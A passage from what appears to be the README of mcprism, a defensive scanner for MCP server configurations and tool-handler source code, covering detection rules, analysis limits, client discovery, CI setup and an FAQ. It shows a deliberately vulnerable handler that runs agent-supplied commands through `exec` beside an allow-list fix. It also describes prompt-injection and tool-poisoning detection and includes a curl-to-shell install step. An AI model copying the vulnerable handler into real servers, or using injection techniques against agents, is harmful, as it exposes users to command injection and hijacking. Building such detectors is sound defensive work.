| MCP807 | Dynamic module `require`/import whose name comes from tool input | medium |
| MCP808 | Secret-like Docker `ARG`/`ENV`; hardcoded credential values are high severity | medium |
| MCP809 | Container base image is not pinned by digest | medium |
| MCP810 | Final container stage explicitly runs as root | medium |

It recognizes the usual safe patterns and stays quiet when they are present, to
keep false positives down:

- A fixed command with arguments passed as an array (`execFile(cmd, args)`,
  `subprocess.run([...])`) instead of a shell string.
- Path confinement: `path.resolve(base, name)` checked against `base + path.sep`,
  or `realpath` + `startswith(base + os.sep)` in Python.
- A constant base URL instead of an agent-chosen host, plus `yaml.safe_load` /
  `SafeLoader`.
- In Go, `exec.Command` with constant args and no shell, a constant URL, and
  `filepath.Join` checked against `base + string(filepath.Separator)`.

This handler is flagged MCP801 because the agent controls the command:

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

The fixed version uses an allow-list and never runs a shell:

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

- The engine uses pattern matching and no third-party parser, keeping the binary
  small and self-contained. JS/TS, Python and Go taint tracking follows local
  aliases and arguments passed through unambiguous helper functions. Go also
  follows unique free functions and methods with inferable receiver types
  across files in the same package, plus exported helpers imported from local
  packages in the scanned Go module (up to eight package hops, 64 files and
  16 MiB per entry). For recognized MCP tool handlers, the `CallToolRequest`
  is treated as untrusted when passed to a resolved helper, so argument
  extraction inside that helper can still be traced to a sink. JS/TS
  recognizes function declarations and block-bodied or concise expression-
  bodied arrow helpers. JS/TS
  follows named, namespace and default ES imports (including default-plus-named
  imports), static CommonJS `require()` calls and direct named calls through a
  module object for exported helpers and their helper chains across relative
  modules inside the scan root, within bounded depth, file count and source
  size. Direct `compilerOptions.paths` mappings from the root `tsconfig.json`
  are followed; inherited or nested tsconfig files are not loaded. For JS/TS,
  taint also follows a helper's simple explicit return expressions when its
  result is assigned directly to a local variable; multiple simple return
  paths are summarized when every return expression is understood. Nested
  functions and unsupported expressions remain unsupported. For these helpers,
  only arguments that reach a returned value stay tainted, so a static
  allow-list lookup does not inherit taint from its key. Single-file
  scans use the file's parent directory as the root.
  Python follows explicitly imported helpers and their helper chains across
  same-directory modules, relative imports within marked parent packages, and
  absolute dotted imports inside the scan root when parent packages are marked,
  within bounded depth, file count and source size. Ambiguous module/package
  names and re-exports remain unresolved.
  Swift follows uniquely named same-file helpers from official `CallTool`
  handlers up to eight calls deep. Directory scans also follow unique
  top-level helpers inside one Swift Package Manager target, within file and
  source-size limits.
  JS/TS, Python and Go also track taint through simple statically named fields;
  Python and Go support literal dictionary/map keys.
  Python tracks direct helper-call assignments when every explicit return
  expression is simple and understood, so taint follows values that reach any
  return while static allow-list results do not inherit taint from lookup keys.
  Bare returns or unsupported call shapes use a conservative fallback. Go
  checks direct helper-call assignments when the helper body is
  one simple return statement; multi-result calls track taint by result
  position, while complex helpers retain conservative tracking. Simple
  tuple/list unpacking assignments, including Python
  `*rest` targets and Go `var` declarations, are supported.
  Rust tracking follows local aliases inside recognized `rmcp #[tool]` methods,
  same-file helpers, and explicitly imported (including grouped imports) or
  directly qualified, uniquely named free functions in the same Cargo package
  during a source-tree scan.
  Be aware of the known limits; a clean report is not proof of safety:
- Cross-file taint tracking is limited to Go same-package free functions,
  inferable methods, and exported free functions in local module packages;
  explicitly imported Python/JS/TS helpers; and Rust free functions imported
  or called with direct `crate`, `self` or `super` paths from the same Cargo
  package, when the function name is unique.
  Rust helper traversal is bounded and excludes test/example/bench and `src/bin`
  trees. Go follows methods on explicitly known types from local module imports;
  opaque or ambiguous receivers remain unresolved. Python and JS/TS module
  traversal is bounded. JavaScript/TypeScript also checks Bun's built-in
  `Bun.spawn`/`Bun.spawnSync` and executed `Deno.Command` instances. The engine
  does not model arbitrary object graphs, general returned values, dynamic
  dispatch, anonymous JS/TS default exports, computed module-object calls, or
  npm package imports. Sink
  matching is pattern-based, so unusual formatting and generated code can still
  be missed or misclassified.
- Source scans stop at 2 MiB per file, 64 MiB of supported source per tree, or
  12 directory levels. Cross-file helper analysis also emits coverage warnings
  when its language-specific depth, file-count or byte limit is reached.
  Skipped files, directories, empty supported-source scans and filesystem
  errors appear in the report; check warnings before treating a clean result as
  complete.
- Go uses the standard-library `go/parser` to locate helper function boundaries
  and recognize inline, directly named, or uniquely resolved method-value
  mcp-go callbacks; it does not
  build a full-program data-flow graph. JS/Python do not use
  tree-sitter.
- Prompt-injection signatures include high-signal Chinese and Traditional
  Chinese variants for instruction overrides, hidden-context disclosure, and
  credential or conversation-history transfer. Matching remains lexical and
  cannot reliably identify every semantic paraphrase.
- Rust analysis recognizes the official `rmcp` `#[tool]` macro and common
  process, `reqwest`, `TcpStream` network, filesystem and secret patterns,
  including direct and grouped `use` aliases for `std::process::Command` and
  `std::fs::File`. It
  follows uniquely named same-file helpers and explicitly imported helpers
  during Cargo directory scans, but does not expand macros or resolve trait
  dispatch.
- JavaScript/TypeScript, Python, Go and Rust receive their documented source
  analysis. Java currently covers explicit SDK callback lambdas, Spring AI
  `@McpTool` methods, same-file helpers and typed direct calls across Java
  files. It does not resolve reflection, interface dispatch or arbitrary bean
  wiring. Other languages get config- and
  metadata-level checks only.

For assurance on a high-risk server, pair mcprism with a full data-flow
analyzer and manual review. Rule details and more examples are in
[docs/SAST.md](docs/SAST.md).

<p align="center">
  <img src="assets/sast.png?v=0.43.85" alt="mcprism source-code review findings" width="94%">
</p>

## What it detects

- Secrets in config. Recognized credential formats (AWS, Google, GitHub, Slack,
  Stripe, GitLab, OpenAI, JWT and more) are flagged by type, and high-entropy
  values that look like generated keys are flagged as suspected secrets.
  Placeholders and `${ENV_VAR}` references are not flagged.
- Cleartext transport and disabled TLS (`http://`,
  `NODE_TLS_REJECT_UNAUTHORIZED=0`).
- Over-broad permissions. Filesystem servers mounted at `/` or the home
  directory; sandbox or permission checks turned off.
- Tool poisoning. High-signal English, Simplified/Traditional Chinese, Japanese,
  Korean, Spanish, French, German, Portuguese, Russian and Arabic
  injection phrases (coverage varies by language), including mixed Chinese-English
  technical directives, plus zero-width/bidirectional Unicode,
  Unicode Tags and Cyrillic/Greek homoglyphs (normalized with NFKC before
  matching), hidden HTML/Markdown and encoded blobs in tool names, descriptions
  and schemas. Plain instructional text is not flagged; directive language is
  only reported when combined with hidden or confusable characters. The same
  checks cover resource and prompt-template metadata.
- Free-form schema parameters. A live server with no source available is
  checked by parameter name for command, URL (SSRF) and path risk when the
  parameter accepts any string. Common Simplified and Traditional Chinese
  descriptions and parameter names are recognized alongside English.
- Dangerous capability combinations, such as shell plus network, file read
  plus network, or file write plus shell.
- Network targets. Cloud metadata endpoints (`169.254.169.254`) and
  private/loopback ranges.
- Supply-chain risk: unpinned packages, typosquat look-alikes, and code run
  straight from a remote URL.
- Policy violations: denied packages/commands/domains and broken network isolation.
- Source-code flaws: supported handlers are checked for command, network and
  file risks, with dynamic-code and deserialization checks where applicable.
  Swift recognizes official SDK `CallTool` handlers and checks process,
  URLSession and filesystem flows. Rust `rmcp #[tool]` handlers are checked for
  process, `reqwest` URL, `TcpStream` destination, filesystem and hardcoded-secret risks.
  C# directory scans follow uniquely resolved helpers across files when calls
  use a concrete type or a receiver with a known concrete type. Kotlin directory
  scans follow explicitly imported, uniquely resolved top-level helpers and
  extension helpers when their receiver or arguments are tainted.
  See [Source-code review](#source-code-review-sast).
- Cross-server tool name collisions, and classified connectivity failures
  (DNS / TLS / refused / timeout / command not found).

The full list with the OWASP crosswalk is in [docs/RULES.md](docs/RULES.md).

## Output formats

| Format | Typical use |
|---|---|
| `table` | Terminal output |
| `json` | Custom tooling |
| `sarif` | GitHub code scanning |
| `md` | Markdown reports / tickets |
| `html` | Shareable standalone report |
| `junit` | Jenkins, GitLab and GitHub test reports |
| `cyclonedx` | SBOM / vulnerability ingestion |
| `csv` | Spreadsheets and GRC workflows |

## Supported clients & transports

Open WebUI keeps MCP connections in its admin UI, not a local config file, so
they are not auto-discovered. See the [Open WebUI review guide](docs/OPEN-WEBUI.md)
to inspect a Streamable HTTP endpoint directly.

Pi reads global servers from `~/.pi/agent/mcp.json` (relocated with
`PI_CODING_AGENT_DIR`) and project servers from `.pi/mcp.json`. Both use the
standard `mcpServers` object and are included in `scan` and `doctor` discovery.

ZCode servers are discovered from `~/.zcode/cli/config.json` and project
`.zcode/config.json` (`mcp.servers`), plus the shared `~/.agents/mcp.json` and
project `.agents/mcp.json` (`mcpServers`). ZCode workspace servers still
require trust inside ZCode before its agent connects to them.

Kimi Code CLI reads user servers from `$KIMI_CODE_HOME/mcp.json` (default
`~/.kimi-code/mcp.json`) and project servers from `.kimi-code/mcp.json`.
Project entries that only change enablement or tool filters inherit their
connection from the user config and are not reported as standalone servers.
The legacy Kimi CLI reads `$KIMI_SHARE_DIR/mcp.json` (default `~/.kimi/mcp.json`).
Enabled Kimi Code plugins are also scanned through `plugins/installed.json` and
their `kimi.plugin.json` (or `.kimi-plugin/plugin.json`) manifests. Disabled
plugins and disabled plugin MCP servers are skipped.

Factory Droid stores user servers in `~/.factory/mcp.json` and shared servers
in `.factory/mcp.json` at the project root or an ancestor folder. mcprism scans
both scopes; the user file is skipped by `--project-only`.

Visual Studio reads `%USERPROFILE%/.mcp.json` for user servers and `.vs/mcp.json`
for solution-specific servers. Both use the standard top-level `servers` map;
`--project-only` skips the user-level file.

mcprism reads the JSON/JSONC MCP config used by Amp, Kilo Code, Kimi Code CLI,
Kimi CLI, Claude Desktop, Claude Code,
Factory Droid, Visual Studio, GitHub Copilot CLI, Antigravity IDE/CLI, Qwen Code, Trae, Junie, JetBrains Air, ZCode, Zed, Cursor,
LM Studio, Jan, Warp, AnythingLLM Desktop, VS Code (GitHub Copilot Chat), Windsurf,
Cline, Roo Code, Continue and similar tools, Kiro's global `~/.kiro/settings/mcp.json`
and project `.kiro/settings/mcp.json`, Amazon Q Developer's global
`~/.aws/amazonq/agents/default.json` and project `.amazonq/default.json`
config (plus the legacy `mcp.json` locations), Gemini CLI's
`~/.gemini/settings.json` and `.gemini/settings.json`, Qwen Code's
`~/.qwen/settings.json` and `.qwen/settings.json`, plus Codex's TOML config.
Continue YAML is also discovered in `~/.continue/config.yaml` and project
`.continue/config.yaml`; JSON/JSONC and YAML server files are discovered under
`~/.continue/mcpServers/` and project `.continue/mcpServers/` directories.
Goose uses YAML too: its user MCP extensions are read from
`~/.config/goose/config.yaml` (or `%APPDATA%/Block/goose/config/config.yaml`
on Windows) under the top-level `extensions` key. On Linux,
`XDG_CONFIG_HOME` overrides the default `~/.config` directory.
LibreChat uses the top-level `mcpServers` mapping in `librechat.yaml`; project
files and the local file named by `CONFIG_PATH` are discovered. mcprism reads
stdio, SSE, and HTTP entries (including Streamable HTTP), checks configured
headers and admin API keys, and skips WebSocket entries. URL-valued `CONFIG_PATH`
settings are not downloaded.
Trae project servers are discovered from `.trae/mcp.json`; Trae requires its
**Enable Project MCP** setting for the IDE itself to load that project config.
To review global servers managed in Trae settings, copy the displayed raw JSON
into a local file and pass it to `mcprism scan`; keep that file private because
it may contain credentials.
Zed uses `context_servers`
in `~/.config/zed/settings.json` (or `~/.zed/settings.json` on macOS) and
`.zed/settings.json` for projects, including profile-specific server maps.
Copilot CLI user servers come from `~/.copilot/mcp-config.json` (or
`$COPILOT_HOME`); project servers come from `.mcp.json` and `.github/mcp.json`.
Installed Copilot CLI plugins are also scanned for bundled MCP servers; the
default plugin root is `~/.copilot/installed-plugins/<marketplace>/<plugin>/`.
OpenCode uses `mcp.servers` in `opencode.json` or
`opencode.jsonc`; local command arrays, environment maps, and remote URLs are
normalized for the same checks. It understands `mcpServers` / `servers` JSON
objects and arrays, and Codex's `[mcp_servers.<name>]` tables. It speaks all
three MCP transports: stdio, Streamable HTTP, and the legacy HTTP+SSE.
Codex discovery checks the system config (`/etc/codex/config.toml` on Unix or
`%ProgramData%/OpenAI/Codex/config.toml` on Windows), the user config
(`$CODEX_HOME/config.toml` or `~/.codex/config.toml`), and project configs
(`.codex/config.toml`). Values referenced by Codex's
`bearer_token_env_var` are only read when you explicitly enable a live probe
with `--dynamic`. Codex and ChatGPT desktop plugins are also checked for bundled
MCP servers in `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json`
(or `~/.codex/plugins/cache/...`); legacy `.mcp.json` is used when `mcp.json`
is absent.
LM Studio uses the user-level `~/.lmstudio/mcp.json` on macOS and Linux and
`%USERPROFILE%/.lmstudio/mcp.json` on Windows.
Jan Desktop and Jan Agent share `mcp_config.json` in Jan's data directory:
`~/Library/Application Support/Jan/data` on macOS,
`~/.local/share/Jan/data` on Linux, and `%APPDATA%/Jan/data` on Windows.
mcprism follows Jan's `data_folder` setting and the `JAN_DATA_ROOT` or
`JAN_DATA_FOLDER` environment overrides. Linux Flatpak installs are also
discovered from `~/.var/app/ai.jan.Jan/data/Jan/data`.
Warp file-based servers are discovered from `~/.warp/.mcp.json` (also used by
Preview), `~/.warp-oss/.mcp.json` for OSS, and the shared
`~/.agents/.mcp.json`. The Warp Agent CLI's separate `~/.warp_cli/.mcp.json`
is also discovered on macOS. Project servers in `.agents/.mcp.json` are found
when scanning a project.
AnythingLLM Desktop uses `plugins/anythingllm_mcp_servers.json` in its storage
directory: `~/Library/Application Support/anythingllm-desktop/storage` on
macOS, `~/.config/anythingllm-desktop/storage` on Linux, and
`%APPDATA%/anythingllm-desktop/storage` on Windows.

Cherry Studio keeps MCP settings in application state instead of a stable
standalone config file. Export servers from **Settings → MCP → MCP Servers →
Add → Export to JSON**. When the exported `mcp-servers.json` is in the project
directory (or one of its parents), `mcprism scan` discovers it automatically;
otherwise pass the exported file path directly. Cherry Studio exports can
contain credentials in environment variables, headers, URLs, or command
arguments; treat the file as sensitive and review it before sharing. See the
[Cherry Studio MCP export guide](https://github.com/CherryHQ/cherry-studio-website/blob/main/docs-site/content/advanced-basic/extensions/mcp/README.md).

Gemini CLI discovery also checks system defaults and settings. The paths are
`/etc/gemini-cli/system-defaults.json` and `/etc/gemini-cli/settings.json` on
Linux, `/Library/Application Support/GeminiCli/system-defaults.json` and
`/Library/Application Support/GeminiCli/settings.json` on macOS, and
`%ProgramData%/gemini-cli/system-defaults.json` and
`%ProgramData%/gemini-cli/settings.json` on Windows. Set
`GEMINI_CLI_SYSTEM_DEFAULTS_PATH` or `GEMINI_CLI_SYSTEM_SETTINGS_PATH` to
override either system path.

Qwen Code discovery also checks system defaults and settings:
`/etc/qwen-code/system-defaults.json` and `/etc/qwen-code/settings.json` on
Linux, `/Library/Application Support/QwenCode/system-defaults.json` and
`/Library/Application Support/QwenCode/settings.json` on macOS, and
`%ProgramData%/qwen-code/system-defaults.json` and
`%ProgramData%/qwen-code/settings.json` on Windows. Set
`QWEN_CODE_SYSTEM_DEFAULTS_PATH` or `QWEN_CODE_SYSTEM_SETTINGS_PATH` to
override either system path. Qwen Code's `httpUrl` setting is treated as a
Streamable HTTP endpoint.

Antigravity IDE and CLI use the global config at
`~/.gemini/config/mcp_config.json`; workspace configs live at
`.agents/mcp_config.json`. The scanner also discovers plugin configs at
`~/.gemini/config/plugins/*/mcp_config.json` and
`.agents/plugins/*/mcp_config.json`. Remote entries using `serverUrl` (or
`url`) are treated as Streamable HTTP endpoints.

OpenCode discovery checks user configs in `~/.config/opencode/`, project
configs named `opencode.json(c)` or `.opencode/opencode.json(c)`, and system
configs under `/etc/opencode/` (Linux), `/Library/Application Support/opencode/`
(macOS), or `%ProgramData%/opencode/` (Windows).

OpenClaw servers are discovered from `~/.openclaw/openclaw.json` (or the file
set by `OPENCLAW_CONFIG_PATH`) and project `openclaw.json` files. Both
`mcp.servers` and node-hosted `nodeHost.mcp.servers` entries are parsed,
including stdio, Streamable HTTP, and legacy SSE definitions.

Hermes Agent uses `mcp_servers` in `~/.hermes/config.yaml`. mcprism also scans
profile configs under `~/.hermes/profiles/*/config.yaml` and a custom
`$HERMES_HOME/config.yaml` when `HERMES_HOME` is set. Stdio, Streamable HTTP,
and explicitly selected SSE servers are supported.

Amp settings are discovered from `~/.config/amp/settings.json(c)` and project
`.amp/settings.json(c)`. mcprism also reads Amp Skill MCP servers from sibling
`mcp.json` files and `mcpServers` in `SKILL.md` YAML frontmatter, including
project skills under `.agents/skills/` and local skills under
`~/.config/agents/skills/`, `~/.agents/skills/`, and `~/.config/amp/skills/`.
Claude-compatible Skill directories are also checked. Additional skill roots
configured through `amp.skills.path` are discovered in user and workspace
settings. Local command definitions and remote `url`/`headers` entries are supported.

Kilo Code stores servers under the `mcp` key in `~/.config/kilo/kilo.json(c)`
or project `kilo.json`/`kilo.jsonc` and `.kilo/kilo.json`/`kilo.jsonc`.
mcprism understands Kilo's command arrays, `environment` maps, and remote
`url`/`headers` entries.

Mistral Vibe stores MCP servers as `[[mcp_servers]]` tables in
`~/.vibe/config.toml` and project `.vibe/config.toml`. Set `VIBE_HOME` to
override the user config directory. Stdio, HTTP, Streamable HTTP, static headers,
and API keys referenced by environment-variable name are recognized. MCP
servers declared in Vibe plugins' `mcp.json` files are also discovered.

Roo Code project discovery checks `.roo/mcp.json`; directory scans also label
this path as a Roo Code config. Global extension settings are discovered from
VS Code-compatible editor storage.

VS Code's editor-managed MCP servers are also discovered from the default user
config and profile-specific `mcp.json` files under `Code/User/profiles/` (and
the corresponding Insiders, Code - OSS, and VSCodium config directories).
Copilot's native user config remains `~/.copilot/mcp-config.json`.

Cline CLI discovery checks `~/.cline/data/settings/cline_mcp_settings.json`.
Set `CLINE_MCP_SETTINGS_PATH` when Cline uses a custom settings path. The
scanner also checks the legacy VS Code extension storage locations.

Amazon Q Developer discovery checks the IDE's global agent config at
`~/.aws/amazonq/agents/default.json` and project config at
`.amazonq/default.json`. It also checks the legacy global and project
`mcp.json` files.

Kiro IDE and CLI share the global `~/.kiro/settings/mcp.json`; the project
config is `.kiro/settings/mcp.json`. Set `KIRO_HOME` to override the global
Kiro directory.

Junie CLI and the JetBrains IDE plugin use `~/.junie/mcp/mcp.json` for user
servers and `.junie/mcp/mcp.json` for project servers. Set `JUNIE_HOME` to
override the user-level directory.

JetBrains Air in IDEs uses `~/.jetbrains/mcp/mcp.json` for user-level servers.
Air project workspaces can share servers from `.air/mcp.json`; directory scans
also identify this file as a JetBrains Air config.

## CI/CD

Run mcprism as a [pre-commit](https://pre-commit.com) hook so changed MCP
configs are checked before they are committed:

```yaml
- repo: https://github.com/HUA503/mcprism
  rev: v0.43.87
  hooks:
    - id: mcprism
```

The hook matches common JSON/JSONC MCP config names, OpenCode and Kilo configs,
and project `.gemini/settings.json`. It accepts configs without MCP servers and
reports parse errors. Override `files` for other config names.

By default, findings are shown but do not block a commit. Add
`args: [--fail-on, high]` to the hook to fail on high or critical findings.
The hook accepts an empty config with a severity gate; report generation and
other audit options still require a server.

Block risky servers in a pipeline with the `ci` profile:

```yaml
- name: Audit MCP servers
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

Publish to GitHub code scanning via SARIF:

```yaml
name: MCP security
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
  security-events: write
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: mcprism
        uses: HUA503/mcprism@v0.43.87
        with:
          target: mcp.json
          source-target: ./server
          sarif-file: mcprism.sarif
          source-sarif-file: mcprism-source.sarif
          # Optional: fail if source files or helper paths could not be fully analyzed.
          # fail-on-coverage-warning: true
          # Optional: this dynamically connects to one server; use an isolated runner without secrets.
          # inventory-target: mcp.json
          # inventory-baseline: mcp.lock.json
      - uses: github/codeql-action/upload-sarif@1bd86f2fdb4b86187fa4059f16f31a3202acc9ea # v4
        if: always() && hashFiles('mcprism.sarif') != '' && (github.event_name != 'pull_request' || github.event.pull_request.head.repo.full_name == github.repository)
        with:
          sarif_file: mcprism.sarif
          category: mcprism-config
      - uses: github/codeql-action/upload-sarif@1bd86f2fdb4b86187fa4059f16f31a3202acc9ea # v4
        if: always() && hashFiles('mcprism-source.sarif') != '' && (github.event_name != 'pull_request' || github.event.pull_request.head.repo.full_name == github.repository)
        with:
          sarif_file: mcprism-source.sarif
          category: mcprism-source
```

The action downloads the matching Linux, macOS, or Windows release, verifies its
SHA-256 checksum, and runs the `ci` profile by default. `source-target` is
optional; when set, the action also runs the static source review and writes a
second SARIF report. This scan never launches the project. Set `scan-config:
false` to run source review alone. Set `policy`,
`suppressions`, `baseline`, or `fail-on` to use your own gate. Its `sarif-file` output can be
passed to the config upload step; `source-sarif-file` is available when
`source-target` is set. Upload the reports with separate categories. The
workflow needs `security-events: write` to publish findings.
The workflow summary lists severity counts and up to five findings per report,
including each rule, location and remediation. It also lists skipped source
paths when SAST coverage is incomplete. The action exposes `findings-count`, `source-findings-count` and
`coverage-warning-count` outputs for downstream steps.
It emits up to 25 GitHub Actions annotations per report by default, so findings
appear directly in the workflow check without a SARIF upload or
`security-events: write` permission. Set `annotations: false` to disable them;
upload SARIF separately to retain findings in GitHub code scanning.
Coverage warnings are visible by default but do not fail the job. Set
`fail-on-coverage-warning: true` to make an incomplete source scan fail; the CLI
equivalent is `mcprism vet ./server --fail-on-coverage-warning`.
GitHub-hosted Linux and macOS runners include `jq` for SARIF summary counts;
Windows uses PowerShell's built-in JSON support.
When the action is pinned to a release tag, it uses that matching binary
version automatically. Pin to a full commit SHA for stricter supply-chain
protection.

To fail CI when one server's MCP definitions change, create a reviewed lock with
`mcprism inventory save mcp.json --output mcp.lock.json`, then set both
`inventory-target` and `inventory-baseline` in the action. This opt-in check
connects to the server to enumerate capabilities and may launch a stdio process; use a
dedicated runner without secrets.
Version 1 locks tracked tools only; regenerate them once with the current
release before using `inventory verify`. To replace the existing lock file,
pass `--force` after reviewing the newly enumerated definitions:
`mcprism inventory save mcp.json --output mcp.lock.json --force`.
The composite action supports Linux, macOS, and Windows GitHub-hosted runners.
For Jenkins, GitLab, or other CI systems, use the CLI examples above.
For a complete GitLab job that installs a pinned release and publishes a JUnit
report even when the scan fails, copy [`examples/gitlab-ci.yml`](examples/gitlab-ci.yml)
and set `MCPRISM_TARGET` to your config file or directory.

JUnit output works with the test report steps in Jenkins and GitLab, and
CycloneDX output can be handed to an SBOM or vulnerability tracker.

## How it works

```mermaid
flowchart TD
  A[Targets: auto-discover / files / directories / URLs / source trees] --> B[Analysis]
  B --> B1[Config rules<br/>static · capability · supply-chain · network]
  B --> B2[Source SAST<br/>tool args to command · SSRF · path sinks]
  B --> B3[MCP handshake<br/>list tools, resources, prompts; poisoning checks]
  B1 --> D[Policy enforcement<br/>overrides · allow/deny · network isolation]
  B2 --> D
  B3 --> D
  D --> E[Suppressions<br/>accepted risk with reason and expiry]
  E --> F[Score 0-100, grade A-F, compliance gate]
  F --> G[Report<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

Static analysis (the default) only reads local config and source files, so it
has no side effects and needs no network. Live probing is opt-in: when you pass
`--dynamic` or `--probe`, mcprism starts or connects to the target server. In
that mode it hands the spawned process a restricted environment (a small
allowlist instead of your full shell; use `--inherit-env` to override) and
applies an egress guard that blocks redirects and dial-out to cloud-metadata
and link-local addresses (169.254.0.0/16, 100.100.100.200, fe80::/10). Even
with those guards, treat an untrusted server as untrusted and probe it inside a
sandbox or VM. If `HTTP_PROXY` or `HTTPS_PROXY` is set, the proxy may resolve
the server hostname itself; mcprism cannot inspect that DNS result, so enforce
the same egress restrictions at the proxy or network layer. Secrets seen on the
command line, in URLs or in evidence are masked in every report format. The
bundled demo server (`examples/testserver`) simulates risky behavior without
performing any of it. The package layout and data flow are described in
[docs/ARCHITECTURE.md](docs/ARCHITECTURE.md).

## When mcprism fits

mcprism is for teams that want one local, CI-friendly review of MCP
configuration, supported server source code and server-provided metadata:

- Use the single Go binary on macOS, Linux or Windows without a Python or Node
  runtime dependency.
- Review local configuration and source fully offline. Live probing is opt-in;
  it lists capabilities but never calls tools.
- Apply policy, baselines and severity gates in CI, with SARIF, JUnit,
  CycloneDX and other machine-readable reports.

The source analyzer uses bounded, language-specific pattern and flow tracking.
For assurance that depends on full-program data flow, runtime fuzzing or
observing tool calls, pair mcprism with a tool built for that analysis. A clean
mcprism report is not a safety certification.

## FAQ

**Does mcprism call my tools or read my data?**
It never invokes `tools/call`. By default, a live probe only initializes the
server and lists capabilities. With the explicit `--read-content` option, it
also sends `resources/read` and `prompts/get`; a server may return file or other
resource data, linked MCP App UI text and rendered prompt text. UI HTML is
scanned as text and is not rendered. Use that option only with a trusted target.
Retrieved text stays local and is not saved in reports, although a matched
evidence snippet can be included when a rule fires.

**Do inventory save and verify start the target?**
Yes. They connect to remote servers or start stdio processes to enumerate metadata. They never call tools. Use a sandbox or a dedicated runner without secrets for untrusted targets; the lock stores tool and prompt names, opaque resource IDs, and hashes, never raw metadata or resource URIs.

**Does it send data anywhere?**
There is no telemetry, and local configs or reports are never uploaded.
`registry search` and `registry audit` send the search term, while `registry scan`
sends the requested server name to the official MCP Registry to fetch public metadata. Other static
scans do not connect anywhere. A live scan (`--dynamic` for scan, `--probe` for
vet) connects to the server you point it at and may start its process; treat it
as untrusted and use a sandbox. Probing refuses cross-host redirects and
connections to cloud-metadata/link-local addresses, and by default does not
pass your shell environment to the spawned server. `--read-content` also asks
the target to read resources and render prompts, so only enable it when that
extra server-side work is appropriate. When a configured HTTP proxy resolves
the target hostname, use proxy or network egress controls as well; mcprism only
checks the direct socket destination and literal target address.

**Will my tokens end up in the report?**
No. Credentials in URL userinfo, `--api-key`/`--token` style arguments,
`key=value` pairs, `Bearer` headers and known token prefixes (AWS, GitHub,
Slack, GitLab, OpenAI, JWT) are masked as `***` in the target string and in
connection errors and finding evidence across all output formats; `inspect`
also redacts recognized credentials before printing a connection error.
Detection still runs on the original values; only rendered output is redacted.

**How is this different from mcp-scan or mcp-audit?**
There are several unrelated projects using names such as “mcp-scan” and
“mcp-audit” (for example, [withaxiom/mcp-scan](https://github.com/withaxiom/mcp-scan),
[anirudh-mehra/mcp-audit](https://github.com/anirudh-mehra/mcp-audit) and
[veloxlabsio/mcp-audit](https://github.com/veloxlabsio/mcp-audit)), and their
features change over time, so this README avoids a fixed competitor checklist.
mcprism focuses on an offline-first single CLI that combines config review,
supported-language source analysis, optional metadata probing and CI
policy/reporting. See [when mcprism fits](#when-mcprism-fits) and the
[analysis limits](#source-code-review-sast).

**A finding is a false positive for my setup. What do I do?**
Fix the underlying issue if you can, or suppress it with a reason and an
expiry. Suppressed items stay visible and expire on their own. See
[docs/POLICIES.md](docs/POLICIES.md). If the rule is wrong or missed a real
risk, send a minimal sanitized example through the
[detection-feedback form](https://github.com/HUA503/mcprism/issues/new?template=detection_feedback.yml).

**Does a clean report mean the server is safe?**
No. mcprism reports known, observable risk. It cannot prove a server is safe,
so only run servers you trust.

## Community and support

Ask usage questions, share workflows, or discuss ideas in
[GitHub Discussions](https://github.com/HUA503/mcprism/discussions); start with
the [bilingual getting-started thread](https://github.com/HUA503/mcprism/discussions/263)
if you are new. For reproducible bugs or detection feedback, use the
[issue forms](https://github.com/HUA503/mcprism/issues/new/choose). Report
security vulnerabilities in mcprism privately using [SECURITY.md](SECURITY.md).
Please remove credentials, private URLs, and sensitive paths before sharing
examples.

## Roadmap

These are working priorities, not release promises. User reports and changes
in the MCP ecosystem can reorder them.

- **Detection quality:** add high-signal checks and reduce false positives as
  the MCP specification and real-world server patterns evolve.
- **Deeper source analysis:** expand bounded cross-file and data-flow coverage
  without overstating what each language analyzer can prove
  ([current limits](docs/SAST.md)).
- **Safer live inspection:** explore an isolated sandbox for opt-in probes;
  static scans should remain the safe default.
- **Client coverage and onboarding:** keep client and plugin discovery current,
  and make findings easier to understand and act on.

Share sanitized examples or vote on priorities in
[GitHub Discussions](https://github.com/HUA503/mcprism/discussions). Use the
[issue forms](https://github.com/HUA503/mcprism/issues/new/choose) for
reproducible detection gaps and bugs.

## Contributing

Issues and PRs are welcome. A good rule contribution is a high-signal,
deterministic check with a low false-positive rate: add it under
`internal/rules` (or `internal/sast` for source analysis), map it to an OWASP
MCP risk, and include positive and safe negative cases. See
[CONTRIBUTING.md](CONTRIBUTING.md) for the contributor guide. The code layout
is in [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md). Run
`go vet ./... && go test ./...` before opening a PR.

## License

[MIT](LICENSE) © mcprism contributors.

mcprism is a defensive tool. It reports risk; it does not prove a server is
safe, and a clean report is not a reason to trust a server you do not understand.


